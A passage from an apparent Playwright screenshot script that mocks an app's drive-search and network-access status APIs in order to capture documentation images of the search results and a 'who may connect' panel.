        counts: { files: 8, released: 8, held: 0, rejected: 0, left_out: 0, not_checked: 0, gone: 0, copied: 8 },
      },
    ];
    await drives.route('**/api/v4/drive?*', (route) => {
      const q = (new URL(route.request().url()).searchParams.get('q') ?? '').trim().toLowerCase();
      const matched = q
        ? driveRows.filter((r) => JSON.stringify(r).toLowerCase().includes(q))
        : driveRows;
      return route.fulfill({
        json: {
          api_status_code: 200,
          api_response: {
            items: matched,
            total: matched.length,
            searched: 248,
            offset: 0,
            limit: 50,
            has_more: false,
          },
        },
      });
    });
    await drives.goto(`${BASE_URL}/drives`, { waitUntil: 'networkidle' });
    await drives.getByRole('searchbox', { name: 'Find an import' }).fill('Harbour Works');
    await drives.getByText('1 match across 248 imports you may see').waitFor();
    const earlier = drives.locator('section[aria-labelledby="earlier"]');
    await earlier.screenshot({ path: path.join(OUT_DIR, '29-drives-search.png') });
    console.log('Captured 29-drives-search.png');

    // 30 - Who may connect on Status -> Connections (Helm NetworkPolicy posture + alert banner)
    const peerAccess = await context.newPage();
    await peerAccess.setViewportSize({ width: 1440, height: 820 });
    await peerAccess.route(/\/api\/v4\/system\/status\/?$/, async (route) => {
      const response = await route.fetch();
      const json = await response.json();
      json.api_response.network_access = {
        http: {
          enabled: true,
          bind: '0.0.0.0:8080',
          loopback_only: false,
          policy: 'network_policy',
          peer_rules: null,
          enforced_by_gantry: false,
          enforcement_verified: false,
          open_to_reachable_clients: false,
          setting_hint: 'networkPolicy.from',
        },
        icap: {
          enabled: true,
          bind: '0.0.0.0:1344',
          loopback_only: false,
          policy: 'open',
          peer_rules: null,
          enforced_by_gantry: false,
          enforcement_verified: false,
          open_to_reachable_clients: true,
          setting_hint: 'networkPolicy.icapFrom',
        },
        smtp: {
          enabled: true,
          bind: '0.0.0.0:2525',
          loopback_only: false,
          policy: 'open',
          peer_rules: null,
          enforced_by_gantry: false,
          enforcement_verified: false,
          open_to_reachable_clients: true,
          setting_hint: 'networkPolicy.smtpFrom',
        },
      };
      await route.fulfill({ response, json });
    });
    await peerAccess.goto(`${BASE_URL}/status?tab=connections`, { waitUntil: 'networkidle' });
    await peerAccess.locator('section[aria-labelledby="who-may-connect"]').waitFor();
    await peerAccess.getByRole('alert').filter({ hasText: 'networkPolicy.icapFrom' }).waitFor();
    await peerAccess.waitForTimeout(300);
    // The sections below have the addresses of this demo, which are not those of the cluster above.
    const table = await peerAccess.locator('section[aria-labelledby="who-may-connect"]').boundingBox();
    await peerAccess.screenshot({
      path: path.join(OUT_DIR, '30-who-may-connect.png'),
      clip: { x: 0, y: 0, width: 1440, height: Math.ceil(table.y + table.height + 12) },
    });
    await peerAccess.unrouteAll({ behavior: 'ignoreErrors' });
    await peerAccess.close();
    console.log('Captured 30-who-may-connect.png');

    await browser.close();
  } finally {
    srv.kill('SIGTERM');
    antivirus.close();
    logs.close();
    mailServer.close();
    fs.rmSync(tmpDir, { recursive: true, force: true });
  }
}

main().catch((err) => {
  console.error(err);
  process.exit(1);
});
